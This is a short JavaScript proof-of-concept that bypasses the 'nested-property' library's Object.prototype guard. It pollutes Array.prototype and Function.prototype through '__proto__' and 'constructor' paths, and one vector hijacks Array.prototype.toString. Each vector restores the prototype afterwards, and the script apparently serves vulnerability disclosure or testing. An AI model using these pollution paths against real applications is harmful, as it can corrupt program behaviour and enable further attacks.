"use strict";

const np = require("nested-property");

// Baseline: direct writes to Object.prototype throw ObjectPrototypeMutationError.
try {
  np.set({}, "__proto__.polluted", true);
  console.log("[baseline] Object.prototype mutated (unexpected)");
} catch (err) {
  console.log(`[baseline] blocked (${err.name}): ${err.message}`);
}

// Vector 1: Array.prototype via __proto__ on a nested array
try {
  np.set({ data: [] }, "data.__proto__.polluted", true);
  console.log("[array __proto__] Array.prototype.polluted =", Array.prototype.polluted);
  console.log("[array __proto__] Object.prototype.polluted =", Object.prototype.polluted);
  console.log("[array __proto__] [].polluted =", [].polluted);
} finally {
  delete Array.prototype.polluted;
}

// Vector 2: Function.prototype via constructor.__proto__
try {
  np.set({}, "constructor.__proto__.polluted", true);
  console.log("[fn constructor.__proto__] Function.prototype.polluted =", Function.prototype.polluted);
  console.log("[fn constructor.__proto__] (() => {}).polluted =", (() => {}).polluted);
} finally {
  delete Function.prototype.polluted;
}

// Vector 3: Overwrite Array.prototype.toString
const origToString = Array.prototype.toString;
try {
  np.set({ data: [] }, "data.__proto__.toString", () => "HIJACKED");
  console.log("[array toString] [1,2,3].toString() =", [1, 2, 3].toString());
  console.log("[array toString] ({}).toString() =", ({}).toString());
} finally {
  Array.prototype.toString = origToString;
}

// Vector 4: Array root + constructor.prototype
try {
  np.set([], "constructor.prototype.injected", "owned");
  console.log("[array constructor.prototype] [].injected =", [].injected);
  console.log("[array constructor.prototype] ({}).injected =", ({}).injected);
} finally {
  delete Array.prototype.injected;
}
